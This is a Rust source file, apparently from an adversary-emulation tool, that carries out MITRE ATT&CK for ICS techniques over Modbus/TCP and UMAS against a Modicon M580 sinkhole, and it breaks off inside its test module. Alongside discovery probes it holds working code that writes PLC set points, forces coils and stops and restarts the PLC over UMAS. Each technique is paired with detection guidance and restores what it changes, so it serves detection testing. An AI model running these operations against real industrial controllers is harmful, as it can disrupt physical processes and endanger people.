// SPDX-FileCopyrightText: GoCortexIO
// SPDX-License-Identifier: AGPL-3.0-or-later

//! The ATT&CK for ICS techniques over Modbus/TCP and UMAS
//! (sinkhole.signalbench.sigre.xyz:502, the sinkhole's Schneider Electric
//! Modicon M580).  One technique per op; every exchange is in
//! todo/ics-s7/design.md with the reference of each frame.  The
//! state-changing ones put back what they changed, in the same connection,
//! where a real attacker would not.
//!
//! Not here, by what the M580 answers (the PLC branch): Program Upload (UMAS
//! 0x33-0x35 are answered FD) and Device Restart (FC 08 is exception 01).

use super::modbus::{
    device_id, exception_text, parse_device_id, prefixed_name, reserve_data, set_bits, strings, umas_time,
    write_coil, write_coils, write_register, write_registers, Mb, UNIT,
};
use super::wire::{cleanup, guarded, run, verdict, Kind, Outcome, Params, Probe, Spec, Transcript, Wire};
use crate::config::TechniqueConfig;
use crate::safety::ics_target::{IcsService, IcsTarget, Leg, StateChange};
use crate::techniques::{AttackTechnique, CleanupFuture, ExecuteFuture, Matrix, Technique};
use async_trait::async_trait;
use std::time::Duration;

/// What a Modbus technique does.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ModbusOp {
    Identify,
    Mode,
    PointsAndTags,
    Monitor,
    IoImage,
    ModifyParameter,
    UnauthorizedMessage,
    ChangeMode,
}

/// One ATT&CK for ICS technique over Modbus/TCP (and UMAS).
#[derive(Debug, Clone, Copy)]
pub struct ModbusProbe {
    pub op: ModbusOp,
}

/// The station name the UMAS reservation is taken as.
pub const STATION: &[u8] = b"SIGNALBENCH";
/// The gap between the reads that tell a scanning program from a still one
/// (the sinkhole's M580 closes a connection idle for 2 s).
const HEARTBEAT_GAP: Duration = Duration::from_millis(600);

const DETECT_MB: &str = "Modbus/TCP on TCP 502 from a host that is not the SCADA master or an engineering station. \
                         Zeek's Modbus analyser and Suricata's Modbus parser decode the MBAP header and the function \
                         code (Zeek's modbus.log, Suricata's modbus keyword), so UMAS shows there as function code \
                         0x5A; its subfunctions (READ_ID, STOP_PLC, ...) are decoded by OT network sensors (Claroty, \
                         Nozomi Networks, Dragos, Cortex XDR/XSIAM with OT data) or matched on their bytes (5A <key> \
                         <subfunction>).";

fn spec_of(op: ModbusOp) -> Spec {
    let (id, name, category, description, detection, log, plan, polling) = match op {
        ModbusOp::Identify => (
            "T0888-MODBUS",
            "Remote System Information Discovery (Modbus TCP)",
            "discovery",
            "Reads a Modbus device's identity: FC 0x2B/0x0E Read Device Identification (basic objects: vendor, \
             product code, revision), FC 0x11 Report Server ID, and Schneider's UMAS INIT_COMM and READ_ID (the CPU's \
             name and hardware id) as Unity Pro and nuclei's Modicon templates send them. Read-only. Target: the \
             sinkhole, which answers as a Modicon M580 (sinkhole.signalbench.sigre.xyz:502), or a Voltron peer, never anything else.",
            "Modbus FC 0x2B/0x0E and 0x11 and UMAS (0x5A) READ_ID from an unexpected host: device fingerprinting.",
            "/tmp/signalbench_t0888_modbus.log",
            "send FC 2B/0E Read Device Identification, FC 11 Report Server ID, UMAS INIT_COMM and UMAS READ_ID",
            None,
        ),
        ModbusOp::Mode => (
            "T0868-MODBUS",
            "Detect Operating Mode (Modbus TCP)",
            "collection",
            "Reads a Modicon PLC's state: UMAS READ_PLC_INFO (the status byte -- reserved or not -- and the project \
             CRCs), then FC 03 of %MW0 (the PLC's seconds counter) three times 600 ms apart: moving means the \
             program is scanning (RUN), still means it is not (an inference, reported as such). Read-only.",
            "UMAS (0x5A) READ_PLC_INFO and repeated FC 03 reads from an unexpected host.",
            "/tmp/signalbench_t0868_modbus.log",
            "send UMAS READ_PLC_INFO, then FC 03 of %MW0 three times 600 ms apart",
            None,
        ),
        ModbusOp::PointsAndTags => (
            "T0861-MODBUS",
            "Point & Tag Identification (Modbus TCP)",
            "collection",
            "Maps a Modicon PLC's project and memory: UMAS INIT_COMM, READ_PROJECT_INFO (the project name and build \
             time) and READ_MEMORY_BLOCK of project block 0x14 (as nuclei's modicon-info reads it: the names it \
             holds -- project, Unity Pro version, workstation), then FC 03 %MW0-%MW124 and FC 01 %M0-%M127 (which \
             registers and coils are in use) and the size of each area, found by one-register reads at a bounded \
             binary search for the first address answered exception 02. Read-only.",
            "UMAS READ_PROJECT_INFO and READ_MEMORY_BLOCK, a sweep of FC 03/FC 01 reads and a run of exception 02 \
             answers (an address-space scan) from an unexpected host.",
            "/tmp/signalbench_t0861_modbus.log",
            "send UMAS INIT_COMM, READ_PROJECT_INFO and READ_MEMORY_BLOCK (block 0x14), FC 03 %MW0-%MW124, FC 01 \
             %M0-%M127, and one-address FC 03 and FC 01 reads finding where each area ends",
            None,
        ),
        ModbusOp::Monitor => (
            "T0801-MODBUS",
            "Monitor Process State (Modbus TCP)",
            "collection",
            "Polls a Modbus PLC's process values as a SCADA master does: each poll FC 04 (input registers) \
             %MW0-%MW11 and FC 03 (holding registers) %MW30-%MW34, polls times (default 5), interval_ms apart \
             (default 1000, at most 1500: the sinkhole closes a connection idle 2 s). Read-only.",
            "Repeated Modbus FC 03/04 reads at a fixed interval from a host that is not the SCADA master or \
             historian.",
            "/tmp/signalbench_t0801_modbus.log",
            "poll FC 04 %MW0-%MW11 and FC 03 %MW30-%MW34, as many times as the polls parameter says (default 5), interval_ms apart (default 1000)",
            Some(1500),
        ),
        ModbusOp::IoImage => (
            "T0877-MODBUS",
            "I/O Image (Modbus TCP)",
            "collection",
            "Reads a Modbus PLC's bit image: FC 01 coils %M0-%M63 and FC 02 discrete inputs %M0-%M63, and reports \
             which are set. Read-only.",
            "Modbus FC 01/02 reads of the bit areas from an unexpected host.",
            "/tmp/signalbench_t0877_modbus.log",
            "send FC 01 (coils) and FC 02 (discrete inputs) for %M0-%M63",
            None,
        ),
        ModbusOp::ModifyParameter => (
            "T0836-MODBUS",
            "Modify Parameter (Modbus TCP)",
            "impair_process_control",
            "Changes a Modbus PLC's set points and puts them back: FC 03 %MW30-%MW34 (set points), FC 06 %MW32 := \
             0x5342 ('SB'), FC 10 %MW30-%MW31 := 0x5342 0x4943 ('SBIC'), FC 03 read back, FC 10 %MW30-%MW32 := the \
             original values, FC 03 read back -- in one connection (a real attacker would not restore them). A \
             restore that fails is reported [PARTIAL].",
            "Modbus FC 06/10 writes to holding registers from a host that is not the SCADA master; the same \
             registers written twice in seconds.",
            "/tmp/signalbench_t0836_modbus.log",
            "send FC 03 %MW30-%MW34, FC 06 %MW32 := 0x5342, FC 10 %MW30-%MW31 := 0x5342 0x4943, FC 03, FC 10 of the \
             original values, FC 03",
            None,
        ),
        ModbusOp::UnauthorizedMessage => (
            "T1692.001-MODBUS",
            "Unauthorized Message: Command Message (Modbus TCP)",
            "impair_process_control",
            "ATT&CK for ICS T1692.001 (which replaced T0855 Unauthorized Command Message): commands a Modbus PLC's \
             coils directly -- FC 01 %M100-%M108, FC 05 %M100 := ON, FC 0F %M101-%M108 := 0x53 ('S'), FC 01 read \
             back, FC 0F %M100-%M108 := the original values, FC 01 read back, in one connection. A restore that \
             fails is reported [PARTIAL].",
            "Modbus FC 05/0F coil writes from a host that is not the SCADA master: outputs forced over the network.",
            "/tmp/signalbench_t1692_001_modbus.log",
            "send FC 01 %M100-%M108, FC 05 %M100 := ON, FC 0F %M101-%M108 := 0x53, FC 01, FC 0F of the original \
             values, FC 01",
            None,
        ),
        ModbusOp::ChangeMode => (
            "T0858-MODBUS",
            "Change Operating Mode (Modbus TCP)",
            "execution",
            "Stops a Modicon PLC and starts it again over UMAS, in Unity Pro's order: INIT_COMM, \
             TAKE_PLC_RESERVATION as SIGNALBENCH (the session key), READ_PLC_INFO, %MW0 read three times (moving: \
             RUN), KEEP_ALIVE, STOP_PLC (0x41), %MW0 three times (still: STOP), KEEP_ALIVE, START_PLC (0x40), %MW0 \
             three times (moving again), RELEASE_PLC_RESERVATION. Nothing is changed unless %MW0 is moving (the \
             program scanning) at the start. The START/STOP bytes follow public UMAS write-ups (no public capture). \
             A PLC not seen running again, or a reservation not released, is reported [PARTIAL].",
            "UMAS (0x5A) TAKE_PLC_RESERVATION, STOP_PLC and START_PLC from any host: a PLC's run state changed over \
             the network.",
            "/tmp/signalbench_t0858_modbus.log",
            "send UMAS INIT_COMM, TAKE_PLC_RESERVATION and READ_PLC_INFO, read %MW0 three times 600 ms apart, and \
             only if it moves STOP_PLC then START_PLC (each followed by three reads of %MW0, KEEP_ALIVE between), \
             then RELEASE_PLC_RESERVATION",
            None,
        ),
    };
    Spec {
        id,
        name,
        category,
        legs: &[Leg { service: IcsService::ModbusTcp, connections: 1 }],
        matrix: Matrix::Ics,
        description,
        detection: format!("{detection} {DETECT_MB}"),
        log,
        plan: plan.to_string(),
        polling,
        saves: None,
    }
}

#[async_trait]
impl AttackTechnique for ModbusProbe {
    fn info(&self) -> Technique {
        spec_of(self.op).info()
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(run(self, config, dry_run, guarded))
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(cleanup(artifacts))
    }
}

#[async_trait]
impl Probe for ModbusProbe {
    fn spec(&self) -> Spec {
        spec_of(self.op)
    }

    async fn exchange<W: Wire>(&self, wire: &mut W, p: &Params, t: &mut Transcript) -> Result<Outcome, String> {
        let first: u16 = rand::random();
        let mut mb = Mb::new(wire, t, p.step, first);
        match self.op {
            ModbusOp::Identify => identify(&mut mb).await,
            ModbusOp::Mode => mode(&mut mb).await,
            ModbusOp::PointsAndTags => points_and_tags(&mut mb).await,
            ModbusOp::Monitor => monitor(&mut mb, p).await,
            ModbusOp::IoImage => io_image(&mut mb).await,
            ModbusOp::ModifyParameter => modify_parameter(&mut mb).await,
            ModbusOp::UnauthorizedMessage => unauthorized_message(&mut mb).await,
            ModbusOp::ChangeMode => change_mode(&mut mb).await,
        }
    }
}

/// A UMAS answer's FD code as text.
fn refused(code: u8) -> String {
    format!("refused (5A FD {code:02x})")
}

async fn identify<W: Wire>(mb: &mut Mb<'_, W>) -> Result<Outcome, String> {
    let mut found = false;
    let reply = mb
        .ask(Kind::Read, UNIT, "FC 2B/0E Read Device Identification (basic)", &device_id(0x01, 0x00))
        .await?;
    let mut identity = None;
    let devid = match parse_device_id(&reply)? {
        Ok(id) => {
            found = true;
            identity = Some(format!(
                "{} {} {}",
                id.object(0).unwrap_or("-").trim_end(),
                id.object(1).unwrap_or("-"),
                id.object(2).unwrap_or("-")
            ));
            format!(
                "vendor '{}', product '{}', revision '{}' (Read Device Identification, conformity {:#04x})",
                id.object(0).unwrap_or("-").trim_end(),
                id.object(1).unwrap_or("-"),
                id.object(2).unwrap_or("-"),
                id.conformity
            )
        }
        Err(code) => format!("Read Device Identification: {}", exception_text(code)),
    };
    let reply = mb.ask(Kind::Read, UNIT, "FC 11 Report Server ID", &[0x11]).await?;
    let server_id = match reply.as_slice() {
        [0x91, code] => format!("Report Server ID: {}", exception_text(*code)),
        [0x11, n, rest @ ..] if usize::from(*n) == rest.len() => {
            format!("Report Server ID: {}", strings(rest, 3).join(" / "))
        }
        _ => format!("Report Server ID: an answer that does not frame ({})", hex::encode(&reply)),
    };
    let init = match mb.umas(Kind::Read, 0, 0x01, &[0x00], "UMAS INIT_COMM").await? {
        Ok(d) if d.len() >= 2 => format!("max UMAS frame {}", u16::from_le_bytes([d[0], d[1]])),
        Ok(_) => "INIT_COMM answered with no frame size".to_string(),
        Err(code) => format!("INIT_COMM {}", refused(code)),
    };
    let read_id = match mb.umas(Kind::Read, 0, 0x02, &[], "UMAS READ_ID").await? {
        Ok(d) => {
            found = true;
            let name = prefixed_name(&d, 22).unwrap_or_else(|| "-".into());
            let others: Vec<String> = strings(d.get(23..).unwrap_or(&[]), 6)
                .into_iter()
                .filter(|s| *s != name)
                .collect();
            format!(
                "UMAS READ_ID: CPU '{name}', hardware id {}{}",
                d.get(..4).map(hex::encode).unwrap_or_else(|| "-".into()),
                if others.is_empty() { String::new() } else { format!(" (also names {})", others.join(", ")) }
            )
        }
        Err(code) => format!("UMAS READ_ID {}", refused(code)),
    };
    let summary = format!("{devid}; {server_id}; {read_id}; {init}");
    if found {
        let mut outcome = Outcome::done(summary);
        outcome.identity = identity;
        Ok(outcome)
    } else {
        Err(format!("no identity answered: {summary}"))
    }
}

/// %MW0 read three times `HEARTBEAT_GAP` apart: the values, and whether they moved.
async fn heartbeat<W: Wire>(mb: &mut Mb<'_, W>) -> Result<(Vec<u16>, bool), String> {
    let mut seen = Vec::new();
    for k in 0..3 {
        if k > 0 {
            tokio::time::sleep(HEARTBEAT_GAP).await;
        }
        match mb.words(0x03, 0, 1).await? {
            Ok(w) => seen.push(w.first().copied().unwrap_or(0)),
            Err(code) => return Err(format!("%MW0 cannot be read: {}", exception_text(code))),
        }
    }
    let moving = seen.windows(2).any(|w| w[0] != w[1]);
    Ok((seen, moving))
}

fn heartbeat_text(seen: &[u16], moving: bool) -> String {
    let values: Vec<String> = seen.iter().map(|v| v.to_string()).collect();
    format!(
        "%MW0 {} over 1.2 s: {}",
        values.join(", "),
        if moving { "moving (the program is scanning: RUN)" } else { "still (the program is not scanning: STOP)" }
    )
}

/// READ_PLC_INFO's status byte and CRCs as text.
fn plc_info_text(d: &[u8]) -> String {
    match (d.get(1), d.get(4..8), d.get(8..12)) {
        (Some(status), Some(a), Some(b)) => format!(
            "READ_PLC_INFO status {status:#04x} ({}), CRCs {} {}",
            if status & 0x08 != 0 { "reserved" } else { "no reservation held" },
            hex::encode(a),
            hex::encode(b)
        ),
        _ => format!("READ_PLC_INFO {}", hex::encode(d)),
    }
}

async fn mode<W: Wire>(mb: &mut Mb<'_, W>) -> Result<Outcome, String> {
    let info = match mb.umas(Kind::Read, 0, 0x04, &[], "UMAS READ_PLC_INFO").await? {
        Ok(d) => plc_info_text(&d),
        Err(code) => format!("READ_PLC_INFO {}", refused(code)),
    };
    let (seen, moving) = heartbeat(mb).await?;
    Ok(Outcome::done(format!("{info}; {}", heartbeat_text(&seen, moving))))
}

/// The size of an area (FC 03 %MW or FC 01 %M): one-address reads at a
/// binary search for the first address answered exception 02.
async fn area_size<W: Wire>(mb: &mut Mb<'_, W>, fc: u8) -> Result<String, String> {
    async fn answered<W: Wire>(mb: &mut Mb<'_, W>, fc: u8, addr: u16) -> Result<Result<(), u8>, String> {
        Ok(if fc == 0x03 {
            mb.words(fc, addr, 1).await?.map(|_| ())
        } else {
            mb.bits(fc, addr, 1).await?.map(|_| ())
        })
    }
    match answered(mb, fc, 0).await? {
        Ok(()) => {}
        Err(code) => return Ok(format!("not mapped (address 0: {})", exception_text(code))),
    }
    let (mut lo, mut hi) = (0u32, 0x1_0000u32);
    while hi - lo > 1 {
        let mid = (lo + hi) / 2;
        match answered(mb, fc, mid as u16).await? {
            Ok(()) => lo = mid,
            Err(0x02) => hi = mid,
            Err(code) => return Ok(format!("not sized (address {mid}: {})", exception_text(code))),
        }
    }
    Ok(if hi == 0x1_0000 { "65536 or more".to_string() } else { hi.to_string() })
}

async fn points_and_tags<W: Wire>(mb: &mut Mb<'_, W>) -> Result<Outcome, String> {
    let mut parts = Vec::new();
    if let Err(code) = mb.umas(Kind::Read, 0, 0x01, &[0x00], "UMAS INIT_COMM").await? {
        parts.push(format!("INIT_COMM {}", refused(code)));
    }
    parts.push(match mb.umas(Kind::Read, 0, 0x03, &[0x00], "UMAS READ_PROJECT_INFO").await? {
        Ok(d) => format!(
            "project '{}' built {} (READ_PROJECT_INFO)",
            prefixed_name(&d, 38).unwrap_or_else(|| "-".into()),
            d.get(18..26).and_then(umas_time).unwrap_or_else(|| "-".into())
        ),
        Err(code) => format!("READ_PROJECT_INFO {}", refused(code)),
    });
    let block = super::modbus::memory_block_data(0x14, 0x64, 0xF6);
    parts.push(match mb.umas(Kind::Read, 0, 0x20, &block, "UMAS READ_MEMORY_BLOCK 0x14 at 0x64").await? {
        Ok(d) => format!("project memory block 0x14 names {}", strings(d.get(3..).unwrap_or(&[]), 4).join(", ")),
        Err(code) => format!("READ_MEMORY_BLOCK {}", refused(code)),
    });
    parts.push(match mb.words(0x03, 0, 125).await? {
        Ok(words) => {
            let used: Vec<bool> = words.iter().map(|w| *w != 0).collect();
            format!("registers in use {}", set_bits("%MW", 0, &used))
        }
        Err(code) => format!("%MW0-%MW124: {}", exception_text(code)),
    });
    parts.push(match mb.bits(0x01, 0, 128).await? {
        Ok(bits) => format!("coils set {}", set_bits("%M", 0, &bits)),
        Err(code) => format!("%M0-%M127: {}", exception_text(code)),
    });
    let words = area_size(mb, 0x03).await?;
    let bits = area_size(mb, 0x01).await?;
    parts.push(format!("%MW holds {words} registers and %M {bits} bits (where FC 03 and FC 01 answer exception 02)"));
    Ok(Outcome::done(parts.join("; ")))
}

async fn monitor<W: Wire>(mb: &mut Mb<'_, W>, p: &Params) -> Result<Outcome, String> {
    let mut first: Option<Vec<u16>> = None;
    let mut last: Vec<u16> = Vec::new();
    let mut set_points = String::new();
    for k in 0..p.polls {
        if k > 0 {
            IcsTarget::pause(p.interval).await;
            if IcsTarget::stopping() {
                return Err(format!("the run was stopped after {k} of {} polls", p.polls));
            }
        }
        let values = mb
            .words(0x04, 0, 12)
            .await?
            .map_err(|code| format!("FC 04 %MW0-%MW11: {}", exception_text(code)))?;
        set_points = match mb.words(0x03, 30, 5).await? {
            Ok(w) => {
                let shown: Vec<String> = w.iter().map(|v| v.to_string()).collect();
                shown.join(" ")
            }
            Err(code) => exception_text(code),
        };
        let shown: Vec<String> = values.iter().map(|v| v.to_string()).collect();
        mb.t.note(format!("poll {}: %MW0-%MW11 {}; %MW30-%MW34 {set_points}", k + 1, shown.join(" ")));
        if first.is_none() {
            first = Some(values.clone());
        }
        last = values;
    }
    let first = first.unwrap_or_default();
    let changes: Vec<String> = first
        .iter()
        .zip(&last)
        .enumerate()
        .map(|(n, (a, b))| if a == b { format!("%MW{n} {a}") } else { format!("%MW{n} {a} -> {b}") })
        .collect();
    let moved = first.iter().zip(&last).filter(|(a, b)| a != b).count();
    Ok(Outcome::done(format!(
        "{} poll(s) {} ms apart: {}; {moved} of {} changed; set points %MW30-%MW34 {set_points}",
        p.polls,
        p.interval.as_millis(),
        changes.join(", "),
        first.len()
    )))
}

async fn io_image<W: Wire>(mb: &mut Mb<'_, W>) -> Result<Outcome, String> {
    let coils = match mb.bits(0x01, 0, 64).await? {
        Ok(b) => format!("coils %M0-%M63 set: {}", set_bits("%M", 0, &b)),
        Err(code) => format!("coils: {}", exception_text(code)),
    };
    let inputs = match mb.bits(0x02, 0, 64).await? {
        Ok(b) => format!("discrete inputs %M0-%M63 set: {}", set_bits("%M", 0, &b)),
        Err(code) => format!("discrete inputs: {}", exception_text(code)),
    };
    Ok(Outcome::done(format!("{coils}; {inputs}")))
}

fn words_text(r: &Result<Result<Vec<u16>, u8>, String>) -> String {
    match r {
        Ok(Ok(w)) => {
            let shown: Vec<String> = w.iter().map(|v| format!("{v:#06x}")).collect();
            shown.join(" ")
        }
        Ok(Err(code)) => exception_text(*code),
        Err(e) => format!("not read ({e})"),
    }
}

fn write_text(r: &Result<Result<(), u8>, String>) -> String {
    match r {
        Ok(Ok(())) => "acknowledged".to_string(),
        Ok(Err(code)) => exception_text(*code),
        Err(e) => e.clone(),
    }
}

async fn modify_parameter<W: Wire>(mb: &mut Mb<'_, W>) -> Result<Outcome, String> {
    let before = match mb.words(0x03, 30, 5).await? {
        Ok(w) if w.len() == 5 => w,
        Ok(_) => return Err("FC 03 gave the wrong number of registers".into()),
        Err(code) => return Ok(Outcome::done(format!("%MW30-%MW34 cannot be read ({}): nothing written", exception_text(code)))),
    };
    let (first, lost) = match mb.write("FC 06 write %MW32 := 0x5342", &write_register(32, 0x5342)).await {
        Ok(Ok(())) => ("acknowledged".to_string(), None),
        Ok(Err(code)) => {
            return Ok(Outcome::done(format!(
                "set points %MW30-%MW34 {}; FC 06 %MW32 := 0x5342 refused: {} -- nothing changed",
                words_text(&Ok(Ok(before))),
                exception_text(code)
            )));
        }
        Err(e) => (format!("sent, its answer lost ({e})"), Some(e)),
    };
    // Changed, or perhaps (its answer lost): from here on, whatever happens,
    // it is put back or said not to be.
    let second = mb
        .write("FC 10 write %MW30-%MW31 := 0x5342 0x4943", &write_registers(30, &[0x5342, 0x4943]))
        .await;
    let marked = mb.words(0x03, 30, 5).await;
    let restore = mb
        .write("FC 10 write %MW30-%MW32 back", &write_registers(30, &before[..3]))
        .await;
    let after = mb.words(0x03, 30, 5).await;
    let back = matches!(&restore, Ok(Ok(()))) && matches!(&after, Ok(Ok(w)) if *w == before);
    let (tail, partial) = verdict(back, lost.is_some(), "the set points");
    let summary = format!(
        "set points %MW30-%MW34 {}: FC 06 %MW32 := 0x5342 ('SB') {first}, FC 10 %MW30-%MW31 := 0x5342 0x4943 \
         ('SBIC') {}, read back {}; FC 10 %MW30-%MW32 := the originals {}, read back {}{tail}",
        words_text(&Ok(Ok(before.clone()))),
        write_text(&second),
        words_text(&marked),
        write_text(&restore),
        words_text(&after),
    );
    Ok(Outcome {
        summary,
        partial,
        saved: None,
        identity: None,
    })
}

fn bits_text(r: &Result<Result<Vec<bool>, u8>, String>) -> String {
    match r {
        Ok(Ok(b)) => b.iter().map(|on| if *on { '1' } else { '0' }).collect(),
        Ok(Err(code)) => exception_text(*code),
        Err(e) => format!("not read ({e})"),
    }
}

async fn unauthorized_message<W: Wire>(mb: &mut Mb<'_, W>) -> Result<Outcome, String> {
    let before = match mb.bits(0x01, 100, 9).await? {
        Ok(b) if b.len() == 9 => b,
        Ok(_) => return Err("FC 01 gave the wrong number of coils".into()),
        Err(code) => return Ok(Outcome::done(format!("%M100-%M108 cannot be read ({}): nothing written", exception_text(code)))),
    };
    let (first, lost) = match mb.write("FC 05 write coil %M100 := ON", &write_coil(100, true)).await {
        Ok(Ok(())) => ("acknowledged".to_string(), None),
        Ok(Err(code)) => {
            return Ok(Outcome::done(format!(
                "coils %M100-%M108 {}; FC 05 %M100 := ON refused: {} -- nothing changed",
                bits_text(&Ok(Ok(before))),
                exception_text(code)
            )));
        }
        Err(e) => (format!("sent, its answer lost ({e})"), Some(e)),
    };
    // Commanded, or perhaps (its answer lost): from here on, whatever
    // happens, the coils are put back or said not to be.
    let pattern: Vec<bool> = (0..8).map(|i| 0x53u8 >> i & 1 == 1).collect();
    let second = mb
        .write("FC 0F write coils %M101-%M108 := 0x53", &write_coils(101, &pattern))
        .await;
    let commanded = mb.bits(0x01, 100, 9).await;
    let restore = mb
        .write("FC 0F write coils %M100-%M108 back", &write_coils(100, &before))
        .await;
    let after = mb.bits(0x01, 100, 9).await;
    let back = matches!(&restore, Ok(Ok(()))) && matches!(&after, Ok(Ok(b)) if *b == before);
    let (tail, partial) = verdict(back, lost.is_some(), "the coils");
    let summary = format!(
        "coils %M100-%M108 {}: FC 05 %M100 := ON {first}, FC 0F %M101-%M108 := 0x53 ('S') {}, read back {}; FC 0F \
         %M100-%M108 := the originals {}, read back {}{tail}",
        bits_text(&Ok(Ok(before.clone()))),
        write_text(&second),
        bits_text(&commanded),
        write_text(&restore),
        bits_text(&after),
    );
    Ok(Outcome {
        summary,
        partial,
        saved: None,
        identity: None,
    })
}

/// UMAS KEEP_ALIVE, as Unity Pro sends it while it holds the reservation;
/// what it answers is only logged.
async fn keep_alive<W: Wire>(mb: &mut Mb<'_, W>, key: u8) {
    let answer = match mb.umas(Kind::Read, key, 0x12, &[], "UMAS KEEP_ALIVE").await {
        Ok(Ok(_)) => "acknowledged".to_string(),
        Ok(Err(code)) => refused(code),
        Err(e) => e,
    };
    mb.t.note(format!("KEEP_ALIVE {answer}"));
}

async fn change_mode<W: Wire>(mb: &mut Mb<'_, W>) -> Result<Outcome, String> {
    // Unity Pro's order (U2): INIT_COMM, then the reservation.
    if let Err(code) = mb.umas(Kind::Read, 0, 0x01, &[0x00], "UMAS INIT_COMM").await? {
        return Ok(Outcome::done(format!("INIT_COMM {}: nothing changed", refused(code))));
    }
    let reserve = reserve_data(*b"SB", STATION);
    let key = match mb
        .umas(
            Kind::Change(StateChange::Reserve),
            0,
            0x10,
            &reserve,
            "UMAS TAKE_PLC_RESERVATION as SIGNALBENCH",
        )
        .await?
    {
        Ok(d) => *d.first().ok_or("a reservation answer with no key")?,
        Err(code) => return Ok(Outcome::done(format!("TAKE_PLC_RESERVATION {}: nothing changed", refused(code)))),
    };
    // Reserved: from here on the reservation is released, or said not to be.
    let mut outcome = reserved(mb, key).await;
    match mb
        .umas(Kind::Change(StateChange::Reserve), key, 0x11, &[], "UMAS RELEASE_PLC_RESERVATION")
        .await
    {
        Ok(Ok(_)) => outcome.summary.push_str("; reservation released"),
        Ok(Err(code)) => {
            outcome.summary.push_str(&format!("; RELEASE_PLC_RESERVATION {} -- the reservation NOT released", refused(code)));
            outcome.partial = true;
        }
        Err(e) => {
            outcome.summary.push_str(&format!("; RELEASE_PLC_RESERVATION: {e} -- the reservation NOT released"));
            outcome.partial = true;
        }
    }
    Ok(outcome)
}

/// With the reservation held (`key`): STOP and START, if the program is
/// seen scanning.  Never an error, so the caller always releases.
async fn reserved<W: Wire>(mb: &mut Mb<'_, W>, key: u8) -> Outcome {
    let info = match mb.umas(Kind::Read, key, 0x04, &[], "UMAS READ_PLC_INFO").await {
        Ok(Ok(d)) => plc_info_text(&d),
        Ok(Err(code)) => format!("READ_PLC_INFO {}", refused(code)),
        Err(e) => format!("READ_PLC_INFO not read ({e})"),
    };
    let head = format!("reserved as SIGNALBENCH (key {key:#04x}; {info})");
    let start_text = match heartbeat(mb).await {
        Ok((seen, true)) => heartbeat_text(&seen, true),
        Ok((seen, false)) => {
            return Outcome::done(format!(
                "{head}; {}: the PLC is not seen running, so nothing was changed",
                heartbeat_text(&seen, false)
            ));
        }
        Err(e) => return Outcome::done(format!("{head}; %MW0 not read ({e}): nothing was changed")),
    };
    keep_alive(mb, key).await;
    // Asked to stop (a signal, the hive's abort): it does not stop the PLC
    // first.  Partial, as the order did not go out.  The last thing before it.
    if IcsTarget::stopping() {
        return Outcome {
            summary: format!("{head}; {start_text}; the run was stopped before STOP_PLC, so the PLC was not stopped"),
            partial: true,
            saved: None,
            identity: None,
        };
    }
    let stop = mb
        .umas(Kind::Change(StateChange::Stop), key, 0x41, &[0xFF, 0x00], "UMAS STOP_PLC")
        .await;
    let (stop_text, lost) = match stop {
        Ok(Ok(_)) => ("UMAS STOP_PLC acknowledged".to_string(), None),
        Ok(Err(code)) => {
            return Outcome::done(format!("{head}; {start_text}; STOP_PLC {} -- nothing changed", refused(code)));
        }
        Err(e) => (format!("UMAS STOP_PLC (its answer lost: {e})"), Some(e)),
    };
    // Stopped, or perhaps (its answer lost): from here on the PLC is started
    // again, or said not to be.
    let stopped = match heartbeat(mb).await {
        Ok((seen, moving)) => heartbeat_text(&seen, moving),
        Err(e) => format!("%MW0 not read ({e})"),
    };
    keep_alive(mb, key).await;
    let start = mb
        .umas(Kind::Change(StateChange::Start), key, 0x40, &[0xFF, 0x00], "UMAS START_PLC")
        .await;
    let again = heartbeat(mb).await;
    // With STOP's answer lost the PLC may never have stopped: moving at the
    // end is then enough, whatever START answered.
    let back = matches!(&again, Ok((_, true))) && (matches!(&start, Ok(Ok(_))) || lost.is_some());
    let start_answer = match &start {
        Ok(Ok(_)) => "acknowledged".to_string(),
        Ok(Err(code)) => refused(*code),
        Err(e) => e.clone(),
    };
    let again_text = match &again {
        Ok((seen, moving)) => heartbeat_text(seen, *moving),
        Err(e) => format!("%MW0 not read ({e})"),
    };
    let mut summary =
        format!("{head}; {start_text} -> {stop_text} -> {stopped} -> UMAS START_PLC {start_answer} -> {again_text}");
    let partial = match (back, &lost) {
        (true, None) => false,
        (true, Some(_)) => {
            summary.push_str(" -- the PLC is running, though STOP_PLC's own answer was lost");
            true
        }
        (false, _) => {
            summary.push_str(" -- the PLC was NOT seen running again");
            true
        }
    };
    Outcome {
        summary,
        partial,
        saved: None,
        identity: None,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::safety::ics_target::IcsRefusal;
    use crate::techniques::ics::modbus::{adu, umas};
    use crate::techniques::ics::wire::script::Script;

    fn h(s: &str) -> Vec<u8> {
        hex::decode(s.replace(' ', "")).unwrap()
    }

    const OPS: [ModbusOp; 8] = [
        ModbusOp::Identify,
        ModbusOp::Mode,
        ModbusOp::PointsAndTags,
        ModbusOp::Monitor,
        ModbusOp::IoImage,
        ModbusOp::ModifyParameter,
        ModbusOp::UnauthorizedMessage,
        ModbusOp::ChangeMode,
    ];

    async fn never(_: IcsTarget, _: Duration) -> Result<Script, IcsRefusal> {
        panic!("a dry run connected")
    }

    #[test]
    fn every_technique_is_ics_with_its_own_id_log_and_target() {
        let mut ids = std::collections::HashSet::new();
        for op in OPS {
            let info = ModbusProbe { op }.info();
            assert!(ids.insert(info.id.clone()), "{}", info.id);
            assert!(info.id.ends_with("-MODBUS") && info.name.ends_with("(Modbus TCP)"), "{}", info.id);
            assert_eq!(info.matrix, crate::techniques::Matrix::Ics);
            // ICS tactics (src/techniques/mod.rs's registry test checks them against cli.rs).
            let tactics = ["discovery", "collection", "execution", "impair_process_control", "inhibit_response_function", "lateral_movement"];
            assert!(tactics.contains(&info.category.as_str()), "{}: {}", info.id, info.category);
            let target = info.parameters.iter().find(|p| p.name == "target_host").unwrap();
            assert_eq!(target.default.as_deref(), Some("sinkhole.signalbench.sigre.xyz"));
        }
        let monitor = ModbusProbe { op: ModbusOp::Monitor }.info();
        let interval = monitor.parameters.iter().find(|p| p.name == "interval_ms").unwrap();
        assert!(interval.description.contains("100-1500"), "{}", interval.description);
    }

    #[tokio::test]
    async fn a_dry_run_sends_nothing_and_creates_nothing() {
        for op in OPS {
            let n: u32 = rand::random();
